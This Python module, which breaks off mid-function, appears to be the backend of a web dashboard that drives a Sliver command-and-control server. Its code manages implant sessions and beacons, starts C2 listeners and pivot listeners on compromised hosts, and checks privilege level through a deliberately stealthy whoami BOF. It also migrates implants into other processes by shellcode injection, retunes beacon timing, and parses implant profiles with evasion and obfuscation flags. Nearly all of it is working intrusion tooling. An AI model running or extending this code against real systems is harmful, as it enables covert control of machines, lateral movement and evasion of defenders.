"""
Persistent SliverClient connection manager.

Maintains a single SliverClient instance on the background async loop.
Provides methods that Flask routes call through the async bridge.
"""

import asyncio
import logging
from typing import Optional

logger = logging.getLogger(__name__)

_client = None
_connected: bool = False
_config_path: Optional[str] = None


async def connect(config_path: str) -> bool:
    global _client, _connected, _config_path
    try:
        from sliver import SliverClientConfig, SliverClient

        config = SliverClientConfig.parse_config_file(config_path)
        _client = SliverClient(config)
        await _client.connect()
        _connected = True
        _config_path = config_path
        logger.info(f"Connected to Sliver server via {config_path}")
        return True
    except Exception as e:
        logger.error(f"Failed to connect to Sliver: {e}")
        _connected = False
        return False


async def get_client():
    """Return the raw SliverClient instance, or None if not connected."""
    if not _connected or _client is None:
        return None
    return _client


async def disconnect() -> None:
    global _client, _connected
    _connected = False
    _client = None
    logger.info("Disconnected from Sliver server")


async def is_connected() -> bool:
    return _connected and _client is not None


async def get_version() -> Optional[str]:
    if not _connected or _client is None:
        return None
    try:
        version = await _client.version()
        return f"{version.Major}.{version.Minor}.{version.Patch}"
    except Exception:
        return None


_session_hostname_cache: dict[str, str] = {}
"""In-memory cache of session/beacon ID -> Hostname, refreshed on every list call."""

_session_username_cache: dict[str, str] = {}
"""In-memory cache of session/beacon ID -> Username, refreshed on every list call."""


def _persist_session_info(table: str, sid: str, hostname: str, username: str):
    """Upsert hostname and username into the sessions/beacons DB table.

    Treats '<err>' the same as empty — if the Sliver proto reports '<err>'
    for a field, we keep the existing DB value (which may have been resolved
    from whoami/sa-whoami output during enrichment).
    """
    try:
        from .database import execute_write
        execute_write(
            f"INSERT INTO {table} (id, hostname, username) VALUES (?, ?, ?) "
            f"ON CONFLICT(id) DO UPDATE SET "
            f"hostname = COALESCE(NULLIF(excluded.hostname, ''), {table}.hostname), "
            f"username = COALESCE(NULLIF(NULLIF(excluded.username, ''), '<err>'), {table}.username)",
            (sid, hostname, username),
        )
    except Exception:
        pass  # DB may not be initialized yet during startup


async def list_sessions() -> list:
    if not _connected or _client is None:
        return []
    try:
        sessions = await _client.sessions()
        result = list(sessions)
        for s in result:
            if s.ID and s.Hostname:
                _session_hostname_cache[s.ID] = s.Hostname
            if s.ID and s.Username:
                _session_username_cache[s.ID] = s.Username
            if s.ID and (s.Hostname or s.Username):
                _persist_session_info("sessions", s.ID, s.Hostname or "", s.Username or "")
        return result
    except Exception as e:
        logger.error(f"Failed to list sessions: {e}")
        return []


async def list_beacons() -> list:
    if not _connected or _client is None:
        return []
    try:
        beacons = await _client.beacons()
        result = list(beacons)
        for b in result:
            if b.ID and b.Hostname:
                _session_hostname_cache[b.ID] = b.Hostname
            if b.ID and b.Username:
                _session_username_cache[b.ID] = b.Username
            if b.ID and (b.Hostname or b.Username):
                _persist_session_info("beacons", b.ID, b.Hostname or "", b.Username or "")
        return result
    except Exception as e:
        logger.error(f"Failed to list beacons: {e}")
        return []


def get_hostname_for_session(session_id: str) -> str:
    """Look up hostname for a session/beacon ID from the in-memory cache.

    The cache is populated by list_sessions()/list_beacons() which run on
    every dashboard poll cycle, so it stays current.
    """
    return _session_hostname_cache.get(session_id, "")


def get_username_for_session(session_id: str) -> str:
    """Look up username for a session/beacon ID from the in-memory cache."""
    return _session_username_cache.get(session_id, "")


async def interact_session(session_id: str):
    if not _connected or _client is None:
        raise ConnectionError("Not connected to Sliver server")
    return await _client.interact_session(session_id)


async def interact_beacon(beacon_id: str):
    if not _connected or _client is None:
        raise ConnectionError("Not connected to Sliver server")
    return await _client.interact_beacon(beacon_id)


async def open_session(beacon_id: str) -> bool:
    """Open an interactive session from a beacon (like 'interactive' in Sliver CLI)."""
    if not _connected or _client is None:
        raise ConnectionError("Not connected to Sliver server")
    from sliver.pb.sliverpb import sliver_pb2

    req = sliver_pb2.OpenSession()
    req.Request.BeaconID = beacon_id
    req.Request.Async = True
    result = await _client._stub.OpenSession(req, timeout=30)
    if result.Response and result.Response.Err:
        raise RuntimeError(result.Response.Err)
    return True


async def kill_session(session_id: str) -> bool:
    if not _connected or _client is None:
        return False
    try:
        await _client.kill_session(session_id)
        return True
    except Exception as e:
        logger.error(f"Failed to kill session {session_id}: {e}")
        return False


async def kill_beacon(beacon_id: str) -> bool:
    if not _connected or _client is None:
        return False
    try:
        await _client.kill_beacon(beacon_id)
        return True
    except Exception as e:
        logger.error(f"Failed to kill beacon {beacon_id}: {e}")
        return False


async def start_listener(listener_type: str, host: str, port: int, **kwargs) -> Optional[dict]:
    if not _connected or _client is None:
        return None
    try:
        if listener_type == "mtls":
            job = await _client.start_mtls_listener(host=host, port=port, persistent=True)
        elif listener_type == "https":
            job = await _client.start_https_listener(host=host, port=port, persistent=True, **kwargs)
        elif listener_type == "http":
            job = await _client.start_http_listener(host=host, port=port, persistent=True, **kwargs)
        elif listener_type == "dns":
            domains = kwargs.get("domains", [])
            job = await _client.start_dns_listener(domains=domains, host=host, port=port, persistent=True)
        elif listener_type == "wg":
            job = await _client.start_wg_listener(host=host, port=port, persistent=True)
        else:
            logger.error(f"Unknown listener type: {listener_type}")
            return None

        if not job or not job.JobID:  # JobID 0 == never bound; don't persist a ghost
            logger.error(f"{listener_type} listener returned no job id (bind likely failed)")
            return None
        return {"id": job.JobID, "type": listener_type, "host": host, "port": port}
    except Exception as e:
        logger.error(f"Failed to start {listener_type} listener: {e}")
        return None


async def stop_listener(job_id: int) -> bool:
    if not _connected or _client is None:
        return False
    try:
        await _client.kill_job(job_id)
        return True
    except Exception as e:
        logger.error(f"Failed to stop listener {job_id}: {e}")
        return False


async def list_jobs() -> list:
    if not _connected or _client is None:
        return []
    try:
        jobs = await _client.jobs()
        return list(jobs)
    except Exception as e:
        logger.error(f"Failed to list jobs: {e}")
        return []


async def start_pivot_listener(session_id: str, pivot_type: str, bind_address: str) -> dict:
    """Start a pivot listener on a session.

    Args:
        session_id: Target session ID.
        pivot_type: "tcp" or "named-pipe".
        bind_address: For TCP: "host:port". For named-pipe: pipe name.

    Returns dict with {id, type, bind_address, session_id}.
    """
    if not _connected or _client is None:
        raise ConnectionError("Not connected to Sliver server")

    from sliver.pb.sliverpb import sliver_pb2

    req = sliver_pb2.PivotStartListenerReq()

    if pivot_type == "tcp":
        req.Type = sliver_pb2.TCP  # 0
        req.BindAddress = bind_address
    elif pivot_type == "named-pipe":
        req.Type = sliver_pb2.NamedPipe  # 2
        req.BindAddress = bind_address
        req.Options.append(True)  # --allow-all
    else:
        raise ValueError(f"Unknown pivot type: {pivot_type}")

    req.Request.SessionID = session_id
    req.Request.Timeout = 30 * 1_000_000_000

    result = await _client._stub.PivotStartListener(req, timeout=30)

    if result.Response and result.Response.Err:
        raise RuntimeError(f"Pivot failed: {result.Response.Err}")

    logger.info(f"Pivot {pivot_type} started on session {session_id[:8]}: {bind_address} (ID={result.ID})")
    return {
        "id": result.ID,
        "type": pivot_type,
        "bind_address": result.BindAddress,
        "session_id": session_id,
    }


async def stop_pivot_listener(session_id: str, pivot_id: int) -> bool:
    """Stop a pivot listener on a session."""
    if not _connected or _client is None:
        return False
    try:
        from sliver.pb.sliverpb import sliver_pb2

        req = sliver_pb2.PivotStopListenerReq()
        req.ID = pivot_id
        req.Request.SessionID = session_id
        req.Request.Timeout = 10 * 1_000_000_000

        await _client._stub.PivotStopListener(req, timeout=10)
        logger.info(f"Pivot listener {pivot_id} stopped on session {session_id[:8]}")
        return True
    except Exception as e:
        logger.error(f"Failed to stop pivot {pivot_id}: {e}")
        return False


async def list_pivot_listeners(session_id: str) -> list:
    """List pivot listeners on a session."""
    if not _connected or _client is None:
        return []
    try:
        interact = await _client.interact_session(session_id)
        return await interact.pivot_listeners()
    except Exception as e:
        logger.error(f"Failed to list pivots for session {session_id[:8]}: {e}")
        return []


async def list_all_pivot_listeners() -> list:
    """List pivot listeners across all active sessions.

    Returns list of dicts with pivot info + session metadata.
    """
    if not _connected or _client is None:
        return []

    sessions = await list_sessions()
    all_pivots = []
    type_names = {0: "tcp", 1: "udp", 2: "named-pipe"}

    for s in sessions:
        if getattr(s, "IsDead", False):
            continue
        try:
            pivots = await list_pivot_listeners(s.ID)
            for p in pivots:
                all_pivots.append({
                    "id": p.ID,
                    "type": type_names.get(p.Type, str(p.Type)),
                    "bind_address": p.BindAddress,
                    "peers": len(p.Pivots) if p.Pivots else 0,
                    "session_id": s.ID,
                    "session_name": s.Name,
                    "hostname": s.Hostname,
                })
        except Exception:
            continue

    return all_pivots


def parse_username_from_whoami(output: str) -> str:
    """Extract username from whoami or sa-whoami output.

    sa-whoami BOF output typically starts with a line like:
        UserName                SID
        ====================== ==================
        IIS APPPOOL\\DefaultAppPool S-1-5-82-...

    whoami /all output has a "USER INFORMATION" section:
        User Name                    SID
        ============================ ==================
        iis apppool\\defaultapppool   S-1-5-82-...

    Returns the username (e.g. 'IIS APPPOOL\\DefaultAppPool') or empty string.
    """
    import re

    if not output:
        return ""

    # Look for lines matching 'DOMAIN\\user  SID' pattern
    # The username is before the SID (S-1-...)
    for line in output.splitlines():
        line = line.strip()
        # Skip header/separator lines
        if not line or line.startswith("=") or line.startswith("-"):
            continue
        if "UserName" in line and "SID" in line:
            continue
        # Match: some_text  S-1-...
        m = re.match(r'^(.+?)\s+S-1-', line)
        if m:
            username = m.group(1).strip()
            if username and "\\" in username:
                return username
    return ""


def parse_privilege_level(whoami_output: str) -> str:
    """Parse whoami /all output and return the highest privilege level.

    Hierarchy (highest weight first):
        enterprise_admin  - S-1-5-21-*-519 (Enterprise Admins)
        domain_admin      - S-1-5-21-*-512 (Domain Admins)
        backup_operator   - group name contains 'Backup Operators'
        local_admin       - S-1-5-32-544 (BUILTIN\\Administrators)
        user              - none of the above

    Uses SID matching as primary method, group name as fallback for
    Backup Operators which has no unique well-known SID pattern.
    """
    import re

    if not whoami_output:
        return "user"

    # Weight map: higher = more privileged
    PRIV_WEIGHTS = {
        "enterprise_admin": 50,
        "domain_admin": 40,
        "backup_operator": 30,
        "local_admin": 20,
        "user": 0,
    }

    detected = "user"
    best_weight = 0

    # SID-based checks (most reliable)
    # Enterprise Admins: S-1-5-21-<domain>-519
    if re.search(r"S-1-5-21-\d+-\d+-\d+-519\b", whoami_output, re.IGNORECASE):
        if PRIV_WEIGHTS["enterprise_admin"] > best_weight:
            detected = "enterprise_admin"
            best_weight = PRIV_WEIGHTS["enterprise_admin"]

    # Domain Admins: S-1-5-21-<domain>-512
    if re.search(r"S-1-5-21-\d+-\d+-\d+-512\b", whoami_output, re.IGNORECASE):
        if PRIV_WEIGHTS["domain_admin"] > best_weight:
            detected = "domain_admin"
            best_weight = PRIV_WEIGHTS["domain_admin"]

    # Local Administrators: S-1-5-32-544
    if "S-1-5-32-544" in whoami_output:
        if PRIV_WEIGHTS["local_admin"] > best_weight:
            detected = "local_admin"
            best_weight = PRIV_WEIGHTS["local_admin"]

    # Backup Operators: no unique SID pattern, match by group name
    if re.search(r"Backup Operators", whoami_output, re.IGNORECASE):
        if PRIV_WEIGHTS["backup_operator"] > best_weight:
            detected = "backup_operator"
            best_weight = PRIV_WEIGHTS["backup_operator"]

    return detected


async def detect_privilege_level(target_id: str, target_type: str = "session") -> tuple[str, str]:
    """Detect privilege level via sa-whoami BOF or whoami.exe fallback.

    Returns one of: 'enterprise_admin', 'domain_admin', 'backup_operator',
    'local_admin', or 'user'.

    Also returns the raw whoami/sa-whoami output as a second value so callers
    can extract the username from it.
    """
    if not _connected or _client is None:
        raise ConnectionError("Not connected to Sliver server")

    if target_type == "beacon":
        interact = await _client.interact_beacon(target_id)
    else:
        interact = await _client.interact_session(target_id)

    # Try sa-whoami BOF first (stealthier than spawning whoami.exe)
    try:
        from ..operations.bof import call_bof, get_bof_path

        bof_path = get_bof_path("sa-whoami", interact.arch)
        if bof_path:
            logger.info(f"Running sa-whoami BOF for {target_type} {target_id[:8]}")
            result = await call_bof(interact, bof_path.read_bytes(), entrypoint="go")
            logger.info(f"sa-whoami BOF returned type={type(result).__name__} for {target_type} {target_id[:8]}, "
                       f"has_Response={hasattr(result, 'Response') and bool(result.Response)}, "
                       f"has_Output={hasattr(result, 'Output') and bool(result.Output)}")

            # For beacons, call_extension is NOT wrapped with @beacon_taskresult,
            # so the immediate response contains a task ID, not the actual output.
            if target_type == "beacon" and hasattr(result, 'Response') and result.Response:
                is_async = getattr(result.Response, 'Async', False)
                task_id = getattr(result.Response, 'TaskID', '')
                logger.info(f"sa-whoami beacon response: Async={is_async}, TaskID={task_id[:8] if task_id else 'none'}")
                if is_async and task_id:
                    from sliver.pb.sliverpb import sliver_pb2
                    result = await _await_beacon_task(
                        target_id, task_id, sliver_pb2.CallExtension, timeout=300
                    )
                    if result is None:
                        logger.info(f"sa-whoami beacon task timed out/failed for {target_id[:8]}, falling through to whoami.exe")

            if result is not None:
                output = result.Output.decode("utf-8", errors="replace") if result.Output else ""
                if output.strip():
                    logger.info(f"sa-whoami output for {target_id[:8]}: {output[:200]}")
                    return parse_privilege_level(output), output
                else:
                    logger.info(f"sa-whoami returned empty output for {target_id[:8]}")
    except Exception as e:
        logger.info(f"sa-whoami BOF failed for {target_type} {target_id[:8]}: {e}")

    # Fallback: whoami.exe /all
    result = await interact.execute("whoami.exe", ["/all"], output=True)

    if target_type == "beacon" and asyncio.isfuture(result):
        result = await asyncio.wait_for(result, timeout=300)

    stdout = result.Stdout.decode("utf-8", errors="replace") if result.Stdout else ""
    return parse_privilege_level(stdout), stdout


async def _await_beacon_task(beacon_id: str, task_id: str, response_type,
                            timeout: float = 300, poll_interval: float = 5):
    """Poll for a beacon task result and return the parsed protobuf response.

    Beacon tasks are asynchronous — the server queues them and the beacon picks
    them up on its next check-in.  This helper polls GetBeaconTaskContent until
    the task state is 'completed', then parses the Response bytes.

    Args:
        beacon_id: The beacon ID.
        task_id: The task ID returned in the initial RPC response.
        response_type: The protobuf message class to parse the result into.
        timeout: Maximum seconds to wait for the task to complete.
        poll_interval: Seconds between poll attempts.

    Returns:
        Parsed protobuf response, or None if the task didn't complete in time.
    """
    from sliver.pb.clientpb import client_pb2
    import time

    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        try:
            content = await _client._stub.GetBeaconTaskContent(
                client_pb2.BeaconTask(ID=task_id), timeout=10
            )
            logger.debug(f"Beacon task {task_id[:8]} state={content.State!r}, has_response={bool(content.Response)}")
            if content.State == "completed":
                if content.Response and response_type is not None:
                    result = response_type()
                    result.ParseFromString(content.Response)
                    return result
                return None
        except Exception as e:
            logger.debug(f"Polling beacon task {task_id[:8]} failed: {e}")
        await asyncio.sleep(poll_interval)
    logger.warning(f"Beacon task {task_id[:8]} timed out after {timeout}s")
    return None


async def get_process_info(target_id: str, target_type: str = "session") -> tuple[str, str]:
    """Call GetPrivs RPC and return (ProcessIntegrity, ProcessName).

    Returns a tuple of human-friendly strings, e.g. ('High', 'svchost.exe').
    Returns ('', '') if detection fails.
    """
    if not _connected or _client is None:
        raise ConnectionError("Not connected to Sliver server")
    try:
        from sliver.pb.sliverpb import sliver_pb2

        req = sliver_pb2.GetPrivsReq()
        if target_type == "beacon":
            req.Request.BeaconID = target_id
            req.Request.Async = True
        else:
            req.Request.SessionID = target_id
        req.Request.Timeout = 30 * 1_000_000_000  # 30s

        result = await _client._stub.GetPrivs(req, timeout=30)

        # For beacons, the immediate response is empty — the actual data
        # comes back when the beacon checks in and executes the task.
        if target_type == "beacon" and result.Response and result.Response.Async:
            task_id = result.Response.TaskID
            if task_id:
                logger.debug(f"GetPrivs queued as beacon task {task_id[:8]} for {target_id[:8]}")
                result = await _await_beacon_task(
                    target_id, task_id, sliver_pb2.GetPrivs, timeout=300
                )
                if result is None:
                    return "", ""

        integrity = result.ProcessIntegrity if result.ProcessIntegrity else ""
        process_name = result.ProcessName if result.ProcessName else ""
        return integrity, process_name
    except Exception as e:
        logger.debug(f"GetPrivs failed for {target_type} {target_id[:8]}: {e}")
        return "", ""


async def get_ifconfig(target_id: str, target_type: str = "session") -> list[str]:
    """Run ifconfig on the target and return a list of IP addresses (without CIDR suffix).

    Filters out loopback (127.x, ::1) and link-local (169.254.x, fe80::) addresses.
    Returns an empty list on failure.
    """
    if not _connected or _client is None:
        raise ConnectionError("Not connected to Sliver server")
    try:
        if target_type == "beacon":
            interact = await _client.interact_beacon(target_id)
        else:
            interact = await _client.interact_session(target_id)

        result = await interact.ifconfig()

        if target_type == "beacon" and asyncio.isfuture(result):
            result = await asyncio.wait_for(result, timeout=300)

        ips = []
        for iface in result.NetInterfaces:
            for addr in iface.IPAddresses:
                ip = addr.split("/")[0]
                if ip.startswith("127.") or ip == "::1":
                    continue
                if ip.startswith("169.254.") or ip.lower().startswith("fe80:"):
                    continue
                ips.append(ip)
        logger.info(f"ifconfig for {target_type} {target_id[:8]}: {ips}")
        return ips
    except Exception as e:
        logger.warning(f"ifconfig failed for {target_type} {target_id[:8]}: {e}")
        return []


async def migrate_target(target_id: str, target_type: str, process_name: str) -> bool:
    """Migrate a session or beacon into a target process by name.

    Uses raw gRPC with server-compatible proto definitions to work around
    field number mismatches in sliver-py 0.0.19.

    Builds a minimal ImplantConfig from the session/beacon's live properties
    (matching what the Sliver CLI does in GetActiveSessionConfig), rather
    than looking up the original build config from ImplantBuilds.  The
    server uses the config to generate shellcode for injection.

    Returns True on success, raises on failure.
    """
    if not _connected or _client is None:
        raise ConnectionError("Not connected to Sliver server")

    from .sliver_proto import ImplantConfig, MigrateReq, MigrateResponse

    if target_type == "beacon":
        interact = await _client.interact_beacon(target_id)
        target_obj = interact._beacon
    else:
        interact = await _client.interact_session(target_id)
        target_obj = interact._session

    # Build config from session/beacon properties (same approach as Sliver CLI's
    # GetActiveSessionConfig / GetActiveBeaconConfig).
    config = ImplantConfig()
    config.ID = target_id
    config.GOOS = getattr(target_obj, "OS", "windows")
    config.GOARCH = getattr(target_obj, "Arch", "amd64")
    config.Debug = True if target_type == "session" else False
    config.Evasion = getattr(target_obj, "Evasion", False)
    config.MaxConnectionErrors = 1000
    config.ReconnectInterval = int(getattr(target_obj, "ReconnectInterval", 60))
    config.Format = 1  # SHELLCODE
    config.IsSharedLib = True  # CLI sets this; server overrides to false for migration
    config.HTTPC2ConfigName = "default"  # Required — server looks this up

    # Default export symbol — required for Go template rendering (main.c references
    # Exports[0] unconditionally).  The server's Generate RPC sets this default but
    # the Migrate RPC handler does not, so we must provide it.
    config.exports.append("StartW")

    if target_type == "beacon":
        config.IsBeacon = True
        config.BeaconInterval = int(getattr(target_obj, "Interval", 60))
        config.BeaconJitter = int(getattr(target_obj, "Jitter", 30))

    # Add active C2 URL and set the corresponding transport include flag
    active_c2 = getattr(target_obj, "ActiveC2", "")
    if active_c2:
        c2_entry = config.C2.add()
        c2_entry.URL = active_c2
        c2_entry.Priority = 0

    # Set transport include flags based on the active C2 transport (like CLI)
    transport = getattr(target_obj, "Transport", "")
    if transport:
        transport_lower = transport.lower()
        if "mtls" in transport_lower:
            config.IncludeMTLS = True
        elif "http" in transport_lower:
            config.IncludeHTTP = True
        elif "dns" in transport_lower:
            config.IncludeDNS = True
        elif "wg" in transport_lower:
            config.IncludeWG = True
        elif "namedpipe" in transport_lower:
            config.IncludeNamePipe = True
        elif "tcppivot" in transport_lower:
            config.IncludeTCP = True

    implant_name = getattr(target_obj, "Name", "")
    logger.info(f"migrate: built config for '{implant_name}' (C2={active_c2}, transport={transport}), looking for {process_name}")

    # Find PID of target process
    processes = await interact.ps()
    target_pid = None
    for proc in processes:
        if hasattr(proc, "Executable") and proc.Executable.lower() == process_name.lower():
            target_pid = proc.Pid
            break

    if target_pid is None:
        raise RuntimeError(f"Process '{process_name}' not found on target")

    # Build MigrateReq with server-compatible proto
    req = MigrateReq()
    req.Pid = target_pid
    req.Config.CopyFrom(config)
    req.Name = implant_name  # Server tries cached shellcode lookup by name first
    req.ProcName = process_name
    if target_type == "beacon":
        req.Request.BeaconID = target_id
        req.Request.Async = True
    else:
        req.Request.SessionID = target_id
    req.Request.Timeout = 60 * 1_000_000_000  # 60s in nanoseconds

    # Send via raw gRPC
    raw_migrate_call = _client._channel.unary_unary(
        "/rpcpb.SliverRPC/Migrate",
        request_serializer=MigrateReq.SerializeToString,
        response_deserializer=lambda raw: raw,
    )
    try:
        raw_result = await raw_migrate_call(req, timeout=60)
    except Exception as e:
        err_str = str(e)
        if "record not found" in err_str or "NOT_FOUND" in err_str:
            raise RuntimeError(
                f"Migrate failed: server returned 'record not found' — "
                f"check that HTTPC2 'default' profile exists on the server"
            ) from e
        raise

    result = MigrateResponse()
    if raw_result:
        result.ParseFromString(raw_result)

    if result.Response and result.Response.Err:
        raise RuntimeError(f"Migrate failed: {result.Response.Err}")

    logger.info(f"{target_type.capitalize()} {target_id[:8]} migrated to {process_name} (PID {target_pid})")
    return True


async def reconfigure_beacon(beacon_id: str, interval_secs: int, jitter_secs: int, reconnect_secs: int) -> None:
    """Reconfigure beacon interval, jitter, and reconnect interval."""
    if not _connected or _client is None:
        raise ConnectionError("Not connected to Sliver server")

    interact = await _client.interact_beacon(beacon_id)

    # sliver-py InteractiveBeacon.reconfigure() may not be exposed,
    # so use the raw gRPC stub directly
    from sliver.pb.sliverpb import sliver_pb2
    from sliver.pb.rpcpb import services_pb2_grpc

    req = sliver_pb2.ReconfigureReq(
        BeaconInterval=interval_secs * 1_000_000_000,
        BeaconJitter=jitter_secs * 1_000_000_000,
        ReconnectInterval=reconnect_secs * 1_000_000_000,
    )
    req.Request.SessionID = ""
    req.Request.BeaconID = beacon_id
    req.Request.Async = True

    await _client._stub.Reconfigure(req)
    logger.info(f"Beacon {beacon_id[:8]} reconfigured: interval={interval_secs}s, jitter={jitter_secs}s")


async def _fetch_profiles_raw() -> list:
    """Fetch implant profiles using raw gRPC bytes + server-compatible protos.

    sliver-py 0.0.19 ships proto definitions with different field numbers
    than current Sliver servers.  We bypass the library's deserializer by
    fetching raw bytes, then parse with our own server-compatible message
    types (from sliver_proto module).
    """
    if not _connected or _client is None:
        return []
    from sliver.pb.commonpb import common_pb2
    from .sliver_proto import ImplantProfiles

    # Fetch raw bytes from gRPC (bypass library's broken deserializer)
    raw_call = _client._channel.unary_unary(
        "/rpcpb.SliverRPC/ImplantProfiles",
        request_serializer=common_pb2.Empty.SerializeToString,
        response_deserializer=lambda raw: raw,
    )
    raw_bytes = await raw_call(common_pb2.Empty(), timeout=10)
    if not raw_bytes:
        return []

    # Parse with server-compatible proto (correct field numbers)
    wrapper = ImplantProfiles()
    wrapper.ParseFromString(raw_bytes)
    return list(wrapper.Profiles)


async def list_profiles() -> list:
    """Return list of implant profile names from the Sliver server."""
    try:
        profiles = await _fetch_profiles_raw()
        return [p.Name for p in profiles]
    except Exception as e:
        logger.error(f"Failed to list profiles: {e}")
        return []


def _nanos_to_str(nanos: int) -> str:
    """Convert nanoseconds to a human-friendly string like '60s' or '5m'."""
    if not nanos:
        return "0s"
    secs = nanos // 1_000_000_000
    if secs <= 0:
        return "<1s"
    if secs >= 3600:
        return f"{secs // 3600}h{(secs % 3600) // 60}m{secs % 60}s"
    if secs >= 60:
        return f"{secs // 60}m{secs % 60}s"
    return f"{secs}s"


async def get_profiles() -> list[dict]:
    """Return full profile details as a list of dicts formatted for display."""
    try:
        profiles = await _fetch_profiles_raw()
    except Exception as e:
        logger.error(f"Failed to fetch profiles from server: {e}", exc_info=True)
        return []

    fmt_map = {0: "Shared Library", 1: "Shellcode", 2: "Executable", 3: "Service"}
    result = []
    for p in profiles:
        try:
            c = p.Config
            c2_urls = []
            try:
                c2_urls = [entry.URL for entry in c.C2]
            except Exception:
                pass
            fmt_val = int(c.Format) if c.Format is not None else 2
            result.append({
                "name": p.Name,
                "is_beacon": bool(c.IsBeacon),
                "os": c.GOOS or "windows",
                "arch": c.GOARCH or "amd64",
                "format": fmt_map.get(fmt_val, str(fmt_val)),
                "c2_urls": c2_urls,
                "obfuscate": bool(c.ObfuscateSymbols),
                "debug": bool(c.Debug),
                "evasion": bool(c.Evasion),
                "max_errors": int(c.MaxConnectionErrors or 0),
                "reconnect_interval": int(c.ReconnectInterval or 0),
                "reconnect_str": _nanos_to_str(int(c.ReconnectInterval or 0)),
                "beacon_interval": int(c.BeaconInterval or 0),
                "beacon_interval_str": _nanos_to_str(int(c.BeaconInterval or 0)),
                "beacon_jitter": int(c.BeaconJitter or 0),
                "beacon_jitter_str": _nanos_to_str(int(c.BeaconJitter or 0)),
                "limit_hostname": c.LimitHostname or "",
                "limit_username": c.LimitUsername or "",
                "limit_datetime": c.LimitDatetime or "",
                "limit_domain_joined": bool(c.LimitDomainJoined),
                "limit_file_exists": c.LimitFileExists or "",
                "limit_locale": c.LimitLocale or "",
            })
        except Exception as e:
            logger.warning(f"Skipping malformed profile '{p.Name}': {e}")
            result.append({
                "name": p.Name,
                "is_beacon": False, "os": "?", "arch": "?",
                "format": "?", "c2_urls": [], "obfuscate": False,
                "debug": False, "evasion": False, "max_errors": 0,
                "reconnect_interval": 0, "reconnect_str": "?",
                "beacon_interval": 0, "beacon_interval_str": "?",
                "beacon_jitter": 0, "beacon_jitter_str": "?",
                "limit_hostname": "", "limit_username": "",
                "limit_datetime": "", "limit_domain_joined": False,
                "limit_file_exists": "", "limit_locale": "",
            })
    return result


async def dump_profile_debug(profile_name: str) -> dict:
    """Fetch a profile from the server and return all raw config fields for debugging."""
    profiles = await _fetch_profiles_raw()
    profile = next((p for p in profiles if p.Name == profile_name), None)
    if not profile:
        return {"error": f"Profile '{profile_name}' not found"}
    c = profile.Config
    c2_urls = []
    try:
        c2_urls = [{"url": e.URL, "priority": e.Priority, "id": e.ID} for e in c.C2]
    except Exception:
        pass
    exports = []
    try:
        exports = list(c.exports)
    except Exception:
        pass
    return {
        "name": profile.Name, "profile_id": profile.ID,
        "config_id": c.ID, "implant_profile_id": c.ImplantProfileID,
        "is_beacon": bool(c.IsBeacon),
        "goos": c.GOOS, "goarch": c.GOARCH,
        "template_name": c.TemplateName,
        "debug": bool(c.Debug), "evasion": bool(c.Evasion),
        "obfuscate_symbols": bool(c.ObfuscateSymbols),
        "sgn_enabled": bool(c.SGNEnabled),
        "format": int(c.Format),
        "is_shellcode": bool(c.IsShellcode),
        "is_shared_lib": bool(c.IsSharedLib),
        "is_service": bool(c.IsService),
        "run_at_load": bool(c.RunAtLoad),
        "include_mtls": bool(c.IncludeMTLS),
        "include_http": bool(c.IncludeHTTP),
        "include_dns": bool(c.IncludeDNS),
        "include_wg": bool(c.IncludeWG),
        "include_namepipe": bool(c.IncludeNamePipe),
        "include_tcp": bool(c.IncludeTCP),
        "connection_strategy": c.ConnectionStrategy,
        "c2": c2_urls,
        "exports": exports,
        "httpc2_config_name": c.HTTPC2ConfigName,
        "net_go_enabled": bool(c.NetGoEnabled),
        "traffic_encoders_enabled": bool(c.TrafficEncodersEnabled),
        "max_connection_errors": int(c.MaxConnectionErrors),
        "reconnect_interval": int(c.ReconnectInterval),
        "beacon_interval": int(c.BeaconInterval),
        "beacon_jitter": int(c.BeaconJitter),
        "poll_timeout": int(c.PollTimeout),
        "limit_hostname": c.LimitHostname,
        "limit_username": c.LimitUsername,
        "limit_datetime": c.LimitDatetime,
        "limit_domain_joined": bool(c.LimitDomainJoined),
        "limit_file_exists": c.LimitFileExists,
        "limit_locale": c.LimitLocale,
        "debug_file": c.DebugFile,
    }


def parse_profile_command(command: str) -> dict:
    """Parse a 'profiles new' style command string into a config dict.

    Accepts flags like: --mtls 192.168.1.10:8888 --os windows --arch amd64
                        --format shellcode --beacon-interval 60s profile-name

    Returns dict with parsed values suitable for save_profile_raw().
    """
    import shlex

    tokens = shlex.split(command.strip())
    # Strip leading "profiles new" if present
    while tokens and tokens[0] in ("profiles", "new"):
        tokens.pop(0)

    config = {
        "is_beacon": True,
        "os": "windows",
        "arch": "amd64",
        "format": 1,  # Shellcode by default
        "c2_urls": [],
        "obfuscate": False,
        "debug": False,
        "evasion": False,
        "max_errors": 1000,
        "reconnect_interval": 60,
        "beacon_interval": 60,
        "beacon_jitter": 30,
        "limit_hostname": "",
        "limit_username": "",
        "limit_datetime": "",
        "limit_domain_joined": False,
        "limit_file_exists": "",
        "limit_locale": "",
        "name": "",
        "skip_symbols": False,
        "run_at_load": False,
        "canaries": [],
        "strategy": "",
        "poll_timeout": 360,
        "connection_strategy": "",
        "timeout": 60,
    }

    def _parse_duration(val: str) -> int:
        """Parse duration string like '60s', '5m', '1h' into seconds."""
        val = val.strip().lower()
        if val.endswith("h"):
            return int(val[:-1]) * 3600
        elif val.endswith("m"):
            return int(val[:-1]) * 60
        elif val.endswith("s"):
            return int(val[:-1])
        return int(val)

    i = 0
    positional = []
    while i < len(tokens):
        tok = tokens[i]
        # C2 protocol flags
        if tok in ("--mtls", "--wg", "--http", "--https", "--dns"):
            proto = tok.lstrip("-")
            i += 1
            if i < len(tokens):
                addr = tokens[i]
                if "://" not in addr:
                    # Normalize: --http with port 443 → https (matches Sliver CLI behavior)
                    if proto == "http" and addr.endswith(":443"):
                        proto = "https"
                    addr = f"{proto}://{addr}"
                config["c2_urls"].append(addr)
        elif tok in ("--named-pipe", "--tcp-pivot"):
            i += 1
            if i < len(tokens):
                config["c2_urls"].append(tokens[i])
        # OS/Arch/Format
        elif tok in ("--os", "-o"):
            i += 1
            if i < len(tokens):
                config["os"] = tokens[i].lower()
        elif tok in ("--arch", "-a"):
            i += 1
            if i < len(tokens):
                config["arch"] = tokens[i].lower()
        elif tok in ("--format", "-f"):
            i += 1
            if i < len(tokens):
                fmt_str = tokens[i].lower()
                fmt_map = {
                    "shared": 0, "shared-lib": 0, "shared_lib": 0, "sharedlib": 0,
                    "shellcode": 1, "sc": 1,
                    "exe": 2, "executable": 2,
                    "service": 3, "svc": 3,
                }
                config["format"] = fmt_map.get(fmt_str, int(fmt_str) if fmt_str.isdigit() else 1)
        # Timing
